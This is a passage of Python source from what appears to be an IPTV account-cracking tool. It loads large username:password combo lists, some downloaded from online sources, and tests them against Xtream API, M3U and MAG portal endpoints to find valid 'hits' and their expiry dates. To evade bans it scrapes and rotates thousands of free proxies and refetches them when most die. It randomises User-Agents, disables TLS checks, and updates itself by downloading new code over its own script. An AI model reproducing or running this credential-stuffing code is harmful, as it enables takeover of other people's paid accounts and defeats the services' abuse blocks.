        return 'ACTIVE ONLINE (unlimited)'
    return f'STATUS: {str(status).upper()}'


def _m3u_check_status(host, port, user, pwd, scheme='http', timeout=10):
    res = {'online': False, 'active': False, 'playlist_ok': False, 'expiry': '-',
           'status_label': 'OFFLINE', 'server': '-', 'http_code': None,
           'm3u_url': '', 'api_url': '', 'epg_url': '',
           'live': 0, 'vod': 0, 'series': 0, 'connections': '-', 'max_conn': '-',
           'created': '-', 'trial': '-', 'note': '', 'tcp_open': False, 'tcp_port': None}
    hostport = host if not port else f"{host}:{port}"
    sch_list = []
    if scheme in ('http', 'https'):
        sch_list.append(scheme)
    for s in ('http', 'https'):
        if s not in sch_list:
            sch_list.append(s)
    try:
        tcp_ports = [int(port)] if port else [80, 443]
        for p in tcp_ports:
            try:
                if _port_scan_one(host, p, 4):
                    res['tcp_open'] = True
                    res['tcp_port'] = p
                    res['online'] = True
                    res['status_label'] = f'SERVER REACHABLE (TCP/{p})'
                    break
            except Exception:
                continue
        if not res['tcp_open'] and port:
            for p in (80, 443):
                try:
                    if _port_scan_one(host, p, 3):
                        res['tcp_open'] = True
                        res['tcp_port'] = p
                        res['online'] = True
                        res['status_label'] = f'SERVER REACHABLE (TCP/{p})'
                        break
                except Exception:
                    continue
    except Exception:
        pass
    primary = sch_list[0]
    res['api_url'] = f"{primary}://{hostport}/player_api.php?username={user}&password={pwd}"
    res['m3u_url'] = f"{primary}://{hostport}/get.php?username={user}&password={pwd}&type=m3u_plus"
    res['epg_url'] = f"{primary}://{hostport}/xmltv.php?username={user}&password={pwd}"
    api_ok = False
    for s in sch_list:
        if api_ok:
            break
        url_api = f"{s}://{hostport}/player_api.php?username={user}&password={pwd}"
        try:
            r = _requests.get(url_api, timeout=timeout, verify=False,
                              headers={
                                  'User-Agent': _ua(),
                                  'Accept': 'application/json,text/html,*/*'},
                              allow_redirects=True)
            res['http_code'] = r.status_code
            srv = r.headers.get('Server', '-') or '-'
            if srv != '-':
                res['server'] = srv
            try:
                body_text = r.text or ''
            except Exception:
                body_text = ''
            try:
                r.close()
            except Exception:
                pass
            if r.status_code == 200:
                res['online'] = True
                res['api_url'] = url_api
                data = None
                try:
                    data = _json.loads(body_text)
                except Exception:
                    data = None
                if isinstance(data, dict):
                    ui = data.get('user_info', None)
                    if isinstance(ui, dict):
                        res['active'] = True
                        try:
                            auth = ui.get('auth')
                            if auth is not None and int(auth) != 1:
                                res['active'] = False
                        except Exception:
                            pass
                        res['expiry'] = translate_expire(ui.get('exp_date'))
                        res['connections'] = str(ui.get('active_cons') or '-')
                        res['max_conn'] = str(ui.get('max_connections') or '-')
                        res['created'] = str(ui.get('created_at') or '-')
                        res['trial'] = 'YES' if str(
                            ui.get(
                                'is_trial',
                                '0')) in (
                            '1',
                            'true',
                            'True') else 'NO'
                        try:
                            res['status_label'] = _user_status_label(ui)
                        except Exception:
                            res['status_label'] = 'ACTIVE ONLINE' if res['active'] else 'SERVER ONLINE'
                        api_ok = True
                    elif ui is None:
                        res['status_label'] = 'SERVER ONLINE (credentials rejected)'
                        api_ok = True
                    else:
                        res['status_label'] = 'SERVER ONLINE (Xtream API)'
                        api_ok = True
                elif '<html' in body_text.lower() or '<!doctype' in body_text.lower():
                    res['status_label'] = 'SERVER ONLINE (HTML - not Xtream API)'
                    api_ok = True
                else:
                    res['status_label'] = 'SERVER ONLINE (unexpected response)'
                    api_ok = True
            elif r.status_code in (401, 403):
                res['online'] = True
                res['status_label'] = f'SERVER ONLINE (HTTP {r.status_code})'
                api_ok = True
            elif r.status_code in (301, 302, 307, 308):
                res['online'] = True
                res['status_label'] = f'SERVER ONLINE (HTTP { r.status_code} redirect)'
                api_ok = True
        except Exception as e:
            if not res['note']:
                res['note'] = f"API {s}: {type(e).__name__}"
            continue
    if not res['playlist_ok']:
        for s in sch_list:
            url_m3u = f"{s}://{hostport}/get.php?username={user}&password={pwd}&type=m3u_plus"
            try:
                r = _requests.get(url_m3u, timeout=timeout, verify=False, stream=True,
                                  headers={'User-Agent': _ua(), 'Accept': '*/*'}, allow_redirects=True)
                code = r.status_code
                if not res['http_code']:
                    res['http_code'] = code
                srv = r.headers.get('Server', '-') or '-'
                if srv != '-' and res['server'] == '-':
                    res['server'] = srv
                chunk = b''
                if code == 200:
                    try:
                        for c in r.iter_content(chunk_size=16384):
                            chunk += c
                            if b'#EXTINF' in chunk:
                                break
                            if len(chunk) >= 131072:
                                break
                    except Exception:
                        pass
                try:
                    r.close()
                except Exception:
                    pass
                if code == 200:
                    res['online'] = True
                    if b'#EXTINF' in chunk:
                        res['playlist_ok'] = True
                        res['active'] = True
                        res['m3u_url'] = url_m3u
                        res['status_label'] = 'ACTIVE ONLINE (M3U verified)'
                        break
            except Exception as e:
                if not res['note']:
                    res['note'] = f"M3U {s}: {type(e).__name__}"
                continue
    if res['tcp_open'] and not res['online']:
        res['online'] = True
    if res['online'] and res['status_label'] == 'OFFLINE':
        res['status_label'] = f"SERVER ONLINE (TCP/{ res['tcp_port']})" if res['tcp_open'] else 'SERVER ONLINE'
    return res


def _do_update_proxies(silent=False, validate=True):
    global _PROXY_LIST
    try:
        by_scheme, total = _download_proxies()
        hard = _hardcoded_proxies_normalized()
        persisted = _load_persisted_proxies()
        ptype = STATE.get('proxy_type', 'mixed')
        if ptype == 'mixed':
            cands = (list(by_scheme['http']) + list(by_scheme['https']) +
                     list(by_scheme['socks4']) + list(by_scheme['socks5']) + hard + persisted)
        else:
            cands = list(by_scheme.get(ptype, []))
            for p in hard + persisted:
                sc = _proxy_scheme_of(p)
                if sc == ptype or (ptype == 'https' and sc == 'http'):
                    cands.append(p)
        if not cands:
            return False
        seen = set()
        cands = [c for c in cands if not (c in seen or seen.add(c))]
        if validate:
            working = _validate_proxies(cands, time_budget=45.0)
            for hp in hard:
                if hp not in working:
                    working.append(hp)
            if not working:
                return False
            _save_validated_proxies(working)
            with _PROXY_LOCK:
                _PROXY_LIST = list(working)
                _PROXY_ROT_IDX[0] = 0
            with STATE_LOCK:
                STATE['proxy_on'] = True
                STATE['last_proxy_refresh'] = _time.time()
                STATE['proxy_str'] = f"Refreshed {len(working)} proxies"[:24]
            return True
        else:
            with _PROXY_LOCK:
                _PROXY_LIST = list(cands)
                _PROXY_ROT_IDX[0] = 0
            with STATE_LOCK:
                STATE['proxy_on'] = True
                STATE['last_proxy_refresh'] = _time.time()
            return True
    except Exception:
        return False

# ═══════════════════════════════════════════════════════════════════
#  AUTO-FETCH PROXIES + AUTO-FETCH COMBOS + FAST LOADER
# ═══════════════════════════════════════════════════════════════════


def fetch_proxies_from_github(limit=5000, workers=500, progress_cb=None):
    import concurrent.futures as _cf
    by_scheme = {
        "http": set(),
        "https": set(),
        "socks4": set(),
        "socks5": set()}
    seen = set()
    total = 0

    def _fetch(src):
        url, hint = src
        try:
            r = _requests.get(url, timeout=12, verify=False,
                              headers={"User-Agent": _ua(), "Accept": "text/plain,*/*"})
            if r.status_code != 200:
                return []
            out = []
            for line in r.text.splitlines():
                p = _normalize_proxy_line(line, forced_scheme=hint)
                if p:
                    out.append(p)
            return out
        except Exception:
            return []

    try:
        with _cf.ThreadPoolExecutor(max_workers=min(16, len(PROXY_SOURCES))) as ex:
            futs = [ex.submit(_fetch, s) for s in PROXY_SOURCES]
            for fut in _cf.as_completed(futs, timeout=90):
                try:
                    for p in fut.result(timeout=1):
                        if p in seen:
                            continue
                        seen.add(p)
                        total += 1
                        sc = _proxy_scheme_of(p)
                        if sc in by_scheme:
                            by_scheme[sc].add(p)
                        else:
                            by_scheme["http"].add(p)
                        if total >= limit:
                            break
                except Exception:
                    continue
                if total >= limit:
                    break
    except Exception:
        pass

    combined = (list(by_scheme["http"]) + list(by_scheme["https"]) +
                list(by_scheme["socks4"]) + list(by_scheme["socks5"]))
    combined = combined[:limit]
    if progress_cb:
        try:
            progress_cb(f"Downloaded {len(combined)} unique proxies")
        except Exception:
            pass

    if STATE.get("use_loaded_only", False):
        return combined

    try:
        working = _validate_proxies(combined, max_workers=min(workers, 256),
                                    time_budget=90.0, progress_cb=None)
    except Exception:
        working = combined
    if progress_cb:
        try:
            progress_cb(f"Validated {len(working)} working proxies")
        except Exception:
            pass
    return working


def _do_auto_fetch_proxies_gui(status_cb=None):
    def _w():
        try:
            if status_cb:
                status_cb("Fetching proxies from GitHub...")
            limit = int(STATE.get("proxy_fetch_limit", 5000))
            workers = int(STATE.get("proxy_fetch_workers", 500))
            plist = fetch_proxies_from_github(limit=limit, workers=workers)
            if plist:
                global _PROXY_LIST
                with _PROXY_LOCK:
                    _PROXY_LIST = list(plist)
                    _PROXY_ROT_IDX[0] = 0
                try:
                    _save_validated_proxies(plist)
                except Exception:
                    pass
                with STATE_LOCK:
                    STATE["proxy_on"] = True
                    STATE["last_proxy_refresh"] = _time.time()
                    STATE["proxy_str"] = f"{len(plist)} proxies ready"[:24]
                try:
                    _map_proxy_countries_async(plist, max_check=60)
                except Exception:
                    pass
                if status_cb:
                    status_cb(f"✓ {len(plist)} proxies loaded & saved")
                try:
                    _map_proxy_countries_async(plist, max_check=60)
                except Exception:
                    pass
            else:
                if status_cb:
                    status_cb("✗ No proxies fetched (network?)")
        except Exception as e:
            if status_cb:
                status_cb(f"✗ Proxy fetch failed: {e}")
    _threading.Thread(target=_w, daemon=True, name="auto-proxy-fetch").start()


def auto_fetch_all_online_combos(status_cb=None):
    def _w():
        results = {}
        for slot in ("alpha", "bravo", "charlie"):
            try:
                if status_cb:
                    status_cb(f"Fetching {slot.upper()} online combo...")
                p = None
                for _try in range(2):
                    p = download_online_combo(force=True, slot=slot)
                    if p and _C.path.isfile(p):
                        break
                    _time.sleep(1.0)
                if p and _C.path.isfile(p):
                    with STATE_LOCK:
                        STATE["combo_" + slot] = p
                    try:
                        with open(p, "r", encoding="utf-8", errors="ignore") as fh:
                            n = sum(
                                1 for L in fh if ":" in L and not L.startswith("#"))
                    except Exception:
                        n = 0
                    results[slot] = (p, n)
                    if status_cb:
                        status_cb(f"✓ {slot.upper()}: {n} combos")
                else:
                    if status_cb:
                        status_cb(
                            f"✗ { slot.upper()}: download failed (retried)")
            except Exception as e:
                if status_cb:
                    status_cb(f"✗ {slot.upper()}: {e}")
        return results
    _threading.Thread(target=_w, daemon=True, name="auto-combo-fetch").start()


def load_combos_fast(paths, workers=32, progress_cb=None, max_total=0):
    if not paths:
        return [], []
    seen = set()
    combos = []
    stats = []
    lock = _threading.Lock()
    t0 = _time.time()

    def _load(p):
        local = []
        try:
            with open(p, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    line = line.strip()
                    if not line or line.startswith("#") or ":" not in line:
                        continue
                    local.append(line)
                    if len(local) % 50000 == 0 and progress_cb:
                        try:
                            progress_cb(
                                f"{_C.path.basename(p)}: {len(local)} lines")
                        except Exception:
                            pass
        except Exception as e:
            return (p, 0, str(e), [])
        return (p, len(local), None, local)

    import concurrent.futures as _cf
    try:
        with _cf.ThreadPoolExecutor(max_workers=min(workers, max(1, len(paths)))) as ex:
            futs = {ex.submit(_load, p): p for p in paths}
            for fut in _cf.as_completed(futs, timeout=300):
                try:
                    p, cnt, err, chunk = fut.result(timeout=120)
                except Exception:
                    continue
                stats.append((p, cnt, err))
                with lock:
                    for line in chunk:
                        if line in seen:
                            continue
                        seen.add(line)
                        combos.append(line)
                        if max_total and len(combos) >= max_total:
                            break
                if progress_cb:
                    try:
                        progress_cb(
                            f"Loaded { len(combos)} combos from { _C.path.basename(p)}")
                    except Exception:
                        pass
    except Exception:
        for p in paths:
            pth, cnt, err, chunk = _load(p)
            stats.append((pth, cnt, err))
            with lock:
                for line in chunk:
                    if line in seen:
                        continue
                    seen.add(line)
                    combos.append(line)
    return combos, stats


# ═══ PROXY HEALTH MONITOR — prunes dead every 5 min ═══
def _proxy_health_loop():
    _time.sleep(30)
    while not EXIT_FLAG.is_set():
        try:
            _time.sleep(60)
            with STATE_LOCK:
                last = STATE.get('last_proxy_health', 0)
            if (_time.time() - last) < 300:
                continue
            with _PROXY_LOCK:
                current = list(_PROXY_LIST)
            if not current:
                with STATE_LOCK:
                    STATE['last_proxy_health'] = _time.time()
                continue
            sample = _random.sample(current, min(40, len(current)))
            dead = []
            for p in sample:
                if STOP_FLAG.is_set() or EXIT_FLAG.is_set():
                    break
                try:
                    if not _validate_one(p, timeout=3):
                        dead.append(p)
                except Exception:
                    dead.append(p)
            if dead:
                with _PROXY_LOCK:
                    _PROXY_LIST[:] = [p for p in _PROXY_LIST if p not in dead]
                    remaining = len(_PROXY_LIST)
                with STATE_LOCK:
                    STATE['last_proxy_health'] = _time.time()
                    STATE['proxy_str'] = f"{remaining} proxies (-{len(dead)} dead)"[
                        :40]
                try:
                    _err_add(f"HEALTH: removed {len(dead)}/{len(sample)}")
                except Exception:
                    pass
                # MASS-BAN: >50% of sample dead → auto-refetch
                try:
                    if len(dead) >= max(2, len(sample) // 2):
                        _err_add(
                            f"MASS-BAN {len(dead)}/{len(sample)} — auto-refreshing")
                        _threading.Thread(
                            target=_do_auto_fetch_proxies_gui,
                            kwargs={
                                'status_cb': lambda m: _err_add(
                                    f"REFRESH: { str(m)[ :40]}")},
                            daemon=True, name="mass-ban-refresh").start()
                except Exception:
                    pass
            else:
                with STATE_LOCK:
                    STATE['last_proxy_health'] = _time.time()
        except Exception:
            try:
                _time.sleep(30)
            except Exception:
                pass


# ═══ COUNTRY-LOCKED PROXY POOL ═══
_PROXY_COUNTRY_MAP = {}
_PROXY_COUNTRY_LOCK = _threading.Lock()


def _map_proxy_countries_async(proxy_list, max_check=60, workers=24):
    import concurrent.futures as _cf
    try:
        sample = _random.sample(proxy_list, min(max_check, len(proxy_list)))
    except Exception:
        sample = list(proxy_list)[:max_check]

    def _check(p):
        try:
            r = _requests.get('http://ip-api.com/json/?fields=countryCode',
                              proxies={'http': p, 'https': p},
                              timeout=5, verify=False)
            if r.status_code == 200:
                cc = (r.json().get('countryCode') or '').upper()
                if cc:
                    return (p, cc)
        except Exception:
            pass
        return None

    def _work():
        try:
            with _cf.ThreadPoolExecutor(max_workers=workers) as ex:
                for res in ex.map(_check, sample):
                    if res:
                        with _PROXY_COUNTRY_LOCK:
                            _PROXY_COUNTRY_MAP[res[0]] = res[1]
        except Exception:
            pass
    _threading.Thread(target=_work, daemon=True, name="proxy-geo").start()


# ═══ PERSISTENT PROXY COUNTRY CACHE — no re-tagging every boot ═══
_PROXY_COUNTRY_CACHE_FILE = None


def _country_cache_path():
    global _PROXY_COUNTRY_CACHE_FILE
    if _PROXY_COUNTRY_CACHE_FILE is None:
        try:
            _PROXY_COUNTRY_CACHE_FILE = _C.path.join(
                proxy_dir(), 'proxy_countries.json')
        except Exception:
            _PROXY_COUNTRY_CACHE_FILE = 'proxy_countries.json'
    return _PROXY_COUNTRY_CACHE_FILE


def _save_country_cache():
    try:
        with _PROXY_COUNTRY_LOCK:
            snapshot = dict(_PROXY_COUNTRY_MAP)
        if not snapshot:
            return
        with open(_country_cache_path(), 'w', encoding='utf-8') as f:
            _json.dump(snapshot, f)
    except Exception:
        pass


def _load_country_cache():
    try:
        p = _country_cache_path()
        if not _C.path.isfile(p):
            return 0
        with open(p, 'r', encoding='utf-8') as f:
            data = _json.load(f)
        if not isinstance(data, dict):
            return 0
        n = 0
        with _PROXY_COUNTRY_LOCK:
            for k, v in data.items():
                if isinstance(v, str) and len(v) == 2:
                    _PROXY_COUNTRY_MAP[k] = v
                    n += 1
        return n
    except Exception:
        return 0


def _country_cache_saver_loop():
    while not EXIT_FLAG.is_set():
        try:
            _time.sleep(300)  # save every 5 min
            _save_country_cache()
        except Exception:
            try:
                _time.sleep(60)
            except Exception:
                pass


def _proxy_auto_refresh_loop():
    while not EXIT_FLAG.is_set():
        try:
            _time.sleep(120)
            with STATE_LOCK:
                enabled = STATE.get('auto_update_proxies', True)
                last = STATE.get('last_proxy_refresh', 0)
                running = STATE.get('running', False)
            if not enabled or running or PAUSE_FLAG.is_set():
                continue
            if (_time.time() - last) >= (PROXY_REFRESH_INTERVAL_HOURS * 3600):
                try:
                    _do_update_proxies(silent=True, validate=True)
                except Exception:
                    pass
        except Exception:
            try:
                _time.sleep(60)
            except Exception:
                pass


def _parse_version(v):
    try:
        return tuple(int(x) for x in re.findall(r'\d+', str(v))[:4])
    except Exception:
        return (0,)


def check_scanner_updates():
    if _C.environ.get('ALPHA_NO_UPDATE_CHECK',
                      '').lower() in ('1', 'true', 'yes'):
        return (False, None, None)
    urls_v = [SCANNER_UPDATE_VERSION_URL] + list(SCANNER_UPDATE_ALT_URLS[:1])
    latest = None
    for u in urls_v:
        try:
            r = _requests.get(u, timeout=4, verify=False,
                              headers={'User-Agent': _ua(), 'Accept': 'text/plain,*/*'})
            if r.status_code == 200:
                txt = (r.text or '').strip()
                if txt:
                    latest = txt.split('\n')[0].strip()
                    break
        except Exception:
            continue
    if not latest:
        return (False, None, None)
    try:
        if _parse_version(latest) > _parse_version(VERSION):
            return (True, latest, SCANNER_UPDATE_SCRIPT_URL)
    except Exception:
        pass
    return (False, latest, None)


def _download_update_script(url, dst_dir):
    urls = [url] + list(SCANNER_UPDATE_SCRIPT_ALT_URLS)
    for u in urls:
        try:
            r = _requests.get(u, timeout=45, verify=False, stream=True,
                              headers={'User-Agent': _ua(), 'Accept': '*/*'})
            if r.status_code != 200:
                continue
            tmp = _C.path.join(dst_dir, f'NEW,TEST,SCANNER.new.{_PID}.py')
            with open(tmp, 'wb') as f:
                for chunk in r.iter_content(262144):
                    if chunk:
                        f.write(chunk)
            if _C.path.getsize(tmp) < 5000:
                try:
                    _C.remove(tmp)
                except Exception:
                    pass
                continue
            try:
                with open(tmp, 'r', encoding='utf-8', errors='ignore') as f:
                    compile(f.read(), tmp, 'exec')
            except Exception:
                try:
                    _C.remove(tmp)
                except Exception:
                    pass
                continue
            return tmp
        except Exception:
            continue
    return None


def _install_update(new_path):
    if not _SCRIPT_PATH:
        return False
    try:
        backup = _SCRIPT_PATH + f'.bak.{int(_time.time())}'
        try:
            _shutil.copy2(_SCRIPT_PATH, backup)
        except Exception:
            pass
        try:
            _shutil.copy2(new_path, _SCRIPT_PATH)
        except Exception:
            try:
                with open(new_path, 'rb') as src, open(_SCRIPT_PATH, 'wb') as dst:
                    _shutil.copyfileobj(src, dst)
            except Exception:
                return False
        try:
            _C.remove(new_path)
        except Exception:
            pass
        return True
    except Exception:
        return False


def _open_folder(folder):
    try:
        if _C.name == 'nt':
            try:
                _C.startfile(folder)
                return
            except Exception:
                pass
        elif _platform.system() == 'Darwin':
            _subprocess.Popen(
                ['open', folder], stdout=_subprocess.DEVNULL, stderr=_subprocess.DEVNULL)
            return
        else:
            if _shutil.which('termux-open'):
                _subprocess.Popen(['termux-open',
                                   folder],
                                  stdout=_subprocess.DEVNULL,
                                  stderr=_subprocess.DEVNULL)
                return
            if _shutil.which('xdg-open'):
                _subprocess.Popen(
                    ['xdg-open', folder], stdout=_subprocess.DEVNULL, stderr=_subprocess.DEVNULL)
                return
    except Exception:
        pass


def _do_exit():
    try:
        with STATE_LOCK:
            STATE['last_action'] = 'EXIT'
        EXIT_FLAG.set()
        STOP_FLAG.set()
    except Exception:
        pass


def _do_abort():
    try:
        if _ABORT_REQUESTED.is_set():
            return
        _ABORT_REQUESTED.set()
        _flash_button('abort', 2.0)
        try:
            SOUND.play_abort()
        except Exception:
            pass
        with STATE_LOCK:
            STATE['status'] = 'ABORTING'
            STATE['last_action'] = 'ABORT'
        STOP_FLAG.set()
    except Exception:
        pass


try:
    import email.utils as _emailutils
except Exception:
    _emailutils = None
try:
    import importlib as _importlib
    _dateutil_parser = _importlib.import_module("dateutil.parser")
except Exception:
    _dateutil_parser = None

_ZERO_DATE_TOKENS = (
    "0000-00-00 00:00:00", "0000-00-00t00:00:00", "0000-00-00",
    "0000/00/00 00:00:00", "0000/00/00", "00.00.0000", "00-00-0000",
    "1970-01-01 00:00:00", "1970-01-01t00:00:00", "1970-01-01",
)


def _is_zero_date(s):
    if s is None:
        return False
    try:
        t = str(s).strip().lower()
    except Exception:
        return False
    if not t:
        return True
    if t in ("0", "none", "null", "false", "-", "nil",
             "n/a", "na", "unlimited", "lifetime"):
        return True
    for z in _ZERO_DATE_TOKENS:
        if t == z:
            return True
    if t.startswith(
            "0000-00-00") or t.startswith("0000/00/00") or t.startswith("0000.00.00"):
        return True
    try:
        if t.isdigit() and int(t) == 0:
            return True
    except Exception:
        pass
    return False


def _parse_to_timestamp(val):
    if val is None:
        return None
    try:
        if isinstance(val, (int, float)):
            try:
                n = int(val)
                if 1000000000000 <= n <= 4102444800000:
                    return float(n) / 1000.0
                if 1000000000 <= n <= 4102444800:
                    return float(n)
                if 100000000 <= n <= 999999999:
                    return float(n)
            except Exception:
                pass
            return None
        sv = str(val).strip()
        if not sv or _is_zero_date(sv):
            return None
        try:
            n = int(float(sv))
            if 1000000000000 <= n <= 4102444800000:
                return float(n) / 1000.0
            if 1000000000 <= n <= 4102444800:
                return float(n)
            if 100000000 <= n <= 999999999:
                return float(n)
        except Exception:
            pass
        for pat in (
            "%Y-%m-%dT%H:%M:%S.%f%z", "%Y-%m-%dT%H:%M:%S%z",
            "%Y-%m-%dT%H:%M:%S.%f", "%Y-%m-%dT%H:%M:%S",
            "%Y-%m-%d %H:%M:%S.%f", "%Y-%m-%d %H:%M:%S", "%Y-%m-%d",
            "%d.%m.%Y %H:%M:%S", "%d.%m.%Y", "%d-%m-%Y %H:%M:%S", "%d-%m-%Y",
            "%Y/%m/%d %H:%M:%S", "%Y/%m/%d", "%d/%m/%Y %H:%M:%S", "%d/%m/%Y",
            "%m/%d/%Y %H:%M:%S", "%m/%d/%Y", "%m-%d-%Y %H:%M:%S", "%m-%d-%Y",
            "%Y%m%d%H%M%S", "%Y%m%d",
        ):
            try:
                _s = sv if len(sv) <= 26 else sv[:26]
                dt = _dt.datetime.strptime(_s, pat)
                if 2001 <= dt.year <= 2100:
                    return dt.timestamp()
            except Exception:
                continue
        if _emailutils is not None:
            try:
                dt = _emailutils.parsedate_to_datetime(sv)
                if dt and 2001 <= dt.year <= 2100:
                    return dt.timestamp()
            except Exception:
                pass
        if _dateutil_parser is not None:
            try:
                dt = _dateutil_parser.parse(sv, fuzzy=False)
                if dt and 2001 <= dt.year <= 2100:
                    return dt.timestamp()
            except Exception:
                pass
    except Exception:
        pass
    return None


def _humanize_remaining(exp_val):
    try:
        ts = _parse_to_timestamp(exp_val)
        if ts is None:
            return None
        now = _time.time()
        diff = ts - now
        expired = diff < 0
        if expired:
            diff = -diff
        total = int(diff)
        years = total // (365 * 86400)
        total %= (365 * 86400)
        months = total // (30 * 86400)
        total %= (30 * 86400)
        days = total // 86400
        total %= 86400
        hours = total // 3600
        total %= 3600
        mins = total // 60
        total %= 60
        sec = total
        parts = []
        if years:
            parts.append(f"{years}y")
        if months:
            parts.append(f"{months}mo")
        if days:
            parts.append(f"{days}d")
        if hours:
            parts.append(f"{hours}h")
        if mins:
            parts.append(f"{mins}m")
        if sec:
            parts.append(f"{sec}s")
        if not parts:
            parts.append("0s")
        prefix = "EXPIRED " if expired else ""
        return prefix + " ".join(parts)
    except Exception:
        return None


_EXPIRY_DIRECT_FIELDS = (
    "expire_billing_date", "subscribed_till", "end_date", "exp_date",
    "expire_date", "expire_birthday", "end_date_time", "expiry",
    "tariff_expired_date", "subscription_end", "account_expiry", "expires",
    "expiration_date", "expiry_date", "date_end", "sub_expiry", "expired_date",
    "valid_until", "valid_till", "valid_to", "expiration", "renewal", "renew", "due_date",
)


def _deep_find_expiry(obj, depth=0, max_depth=12):
    if depth > max_depth:
        return (None, None)
    try:
        if isinstance(obj, dict):
            for f in _EXPIRY_DIRECT_FIELDS:
                if f in obj and obj[f]:
                    v = str(obj[f]).strip()
                    if v.lower() in ("0", "none", "null", "false", "", "unlimited", "lifetime", "-"):
                        continue
                    if _parse_to_timestamp(v) is not None:
                        return (f, v)
            if "phone" in obj and obj["phone"]:
                try:
                    pn = float(str(obj["phone"]).strip())
                    if 1577836800 <= pn <= 2524608000:
                        return ("phone", str(obj["phone"]))
                except Exception:
                    pass
            for k, v in obj.items():
                if isinstance(v, (dict, list)):
                    rk, rv = _deep_find_expiry(v, depth + 1, max_depth)
                    if rk is not None:
                        return (rk, rv)
        elif isinstance(obj, list):
            for item in obj:
                rk, rv = _deep_find_expiry(item, depth + 1, max_depth)
                if rk is not None:
                    return (rk, rv)
    except Exception:
        pass
    return (None, None)


def parse_expiry_robust(data):
    """Robustly parse an expiry value into (display_string, timestamp).

    Handles every input type seen in the field:
      • bare int/float     → M3U exp_date as JSON number
      • bare numeric str   → M3U exp_date as JSON string
      • date string        → "2026-12-31", "01.01.2026", ISO, etc.
      • raw JSON string    → MAC account_info response
      • dict / list        → already-parsed JSON
      • None / "" / "0" / "null" / "lifetime" → LIFETIME
    """
    raw_val = None

    # CASE 1: int/float direct (M3U exp_date as JSON number)
    if isinstance(data, (int, float)) and not isinstance(data, bool):
        try:
            n = int(data)
            ts = None
            if 1000000000000 <= n <= 4102444800000:
                ts = float(n) / 1000.0
            elif 1000000000 <= n <= 4102444800:
                ts = float(n)
            elif 100000000 <= n <= 999999999:
                ts = float(n)
            if ts is not None and ts > 0:
                try:
                    dt = _dt.datetime.fromtimestamp(ts)
                    display = dt.strftime("%d.%m.%Y %H:%M:%S")
                    human = _humanize_remaining(ts)
                    if human:
                        display = display + " (" + human + ")"
                    return display, ts
                except Exception:
                    pass
        except Exception:
            pass

    # CASE 2: string input
    if isinstance(data, str):
        sv = data.strip()
        if not sv or _is_zero_date(sv):
            return "LIFETIME", 9999999999
        _skip_vals = ("lifetime", "unlimited", "-1", "forever", "permanent",
                      "infinite", "none", "null", "false")
        if sv.lower() not in _skip_vals:
            if _parse_to_timestamp(sv) is not None:
                raw_val = sv
        if raw_val is None:
            try:
                j = _json.loads(sv)
                _f, raw_val = _deep_find_expiry(j)
            except Exception:
                for f in _EXPIRY_DIRECT_FIELDS + ("phone",):
                    try:
                        m = re.search(
                            '"' + str(f) + r'\s*:\s*"?([^",}\s]+)"?', sv)
                        if m:
                            v = m.group(1).strip()
                            if _is_zero_date(v):
                                continue
                            if v.lower() in ("0", "none", "null", "false", "", "unlimited", "lifetime"):
                                continue
                            if f == "phone":
                                try:
                                    if not (1577836800 <= float(
                                            v) <= 2524608000):
                                        continue
                                except Exception:
                                    continue
                            raw_val = v
                            break
                    except Exception:
                        continue

    # CASE 3: dict / list / anything else
    if raw_val is None and not isinstance(data, (int, float, str)):
        _f, raw_val = _deep_find_expiry(data)

    if not raw_val or _is_zero_date(raw_val):
        return "LIFETIME", 9999999999

    ts = _parse_to_timestamp(raw_val)
    if ts is None:
        return "UNPARSED: " + str(raw_val)[:20], 9999999998

    try:
        dt = _dt.datetime.fromtimestamp(ts)
        display = dt.strftime("%d.%m.%Y %H:%M:%S")
    except Exception:
        display = str(raw_val)[:20]
    human = _humanize_remaining(raw_val)
    if human:
        display = display + " (" + human + ")"
    return display, ts


def is_hit_valid(resp):
    if resp is None:
        return False
    try:
        if resp.status_code != 200:
            return False
    except Exception:
        return False
    data = None
    try:
        data = resp.json()
    except Exception:
        try:
            data = _json.loads(resp.text or '')
        except Exception:
            return False
    if not isinstance(data, dict):
        return False
    ui = data.get('user_info')
    if not isinstance(ui, dict):
        ui = data
    auth = ui.get('auth') if ui.get('auth') is not None else data.get('auth')
    if auth is None:
        return False
    try:
        if int(auth) != 1:
            return False
    except (ValueError, TypeError):
        return False
    uname = ui.get('username')
    if uname is None or not str(uname).strip():
        return False
    edate = ui.get('exp_date')
    if edate is not None:
        eds = str(edate).strip().lower()
        if eds not in ('', '0', 'none', 'null', 'false'):
            try:
                n = int(float(eds))
                if n > 0 and n < _time.time():
                    return False
            except Exception:
                pass
    st = ui.get('status')
    if st is not None:
        sl = str(st).strip().lower()
        if sl in ('expired', 'banned', 'disabled', 'suspended', 'inactive'):
            return False
    return True


def _do_get(url, timeout=12, stream=False, headers=None, proxy=None):
    _apply_request_delay()
    if headers is None:
        hdrs = _headers()
    else:
        # Force fresh UA on every request, even if caller passed headers
        hdrs = dict(headers)
        if 'User-Agent' in hdrs or 'user-agent' in {
                k.lower(): v for k, v in hdrs.items()}:
            for k in list(hdrs.keys()):
                if k.lower() == 'user-agent':
                    hdrs[k] = _ua()
        else:
            hdrs['User-Agent'] = _ua()
    proxies = proxy if proxy else None
    if _CS_SESSION is not None:
        try:
            r = _CS_SESSION.get(
                url,
                timeout=timeout,
                verify=False,
                stream=stream,
                headers=hdrs,
                proxies=proxies)
            if r is not None and r.status_code < 500:
                return r
            try:
                if r is not None:
                    r.close()
            except Exception:
                pass
        except Exception:
            pass
    return _requests.get(url, headers=hdrs, timeout=timeout,
                         verify=False, stream=stream, proxies=proxies)


def _mag_headers(extra=None):
    h = {
        'User-Agent': IPTV_MAG_UAS[1],
        'Cookie': SQUID_COOKIE,
        'Accept': '*/*',
        'Connection': 'close',
        'Accept-Encoding': 'gzip, deflate'}
    if extra:
        h.update(extra)
    return h


def _do_get_mag(url, timeout=12, stream=False, proxy=None,
                use_cloudfront_host=False):
    hdrs = _mag_headers()
    if use_cloudfront_host:
        hdrs['Host'] = CLOUDFRONT_HOST_OVERRIDE
    proxies = proxy or None
    if _CS_SESSION is not None:
        try:
            r = _CS_SESSION.get(
                url,
                timeout=timeout,
                verify=False,
                stream=stream,
                headers=hdrs,
                proxies=proxies)
            if r is not None and r.status_code < 500:
                return r
            try:
                if r is not None:
                    r.close()
            except Exception:
                pass
        except Exception:
            pass
    try:
        return _requests.get(url, headers=hdrs, timeout=timeout,
                             verify=False, stream=stream, proxies=proxies)
    except Exception:
        return None


IMAGE_SUCCESS_CODES = {200, 302, 304, 404, 405, 406, 409, 462, 520}
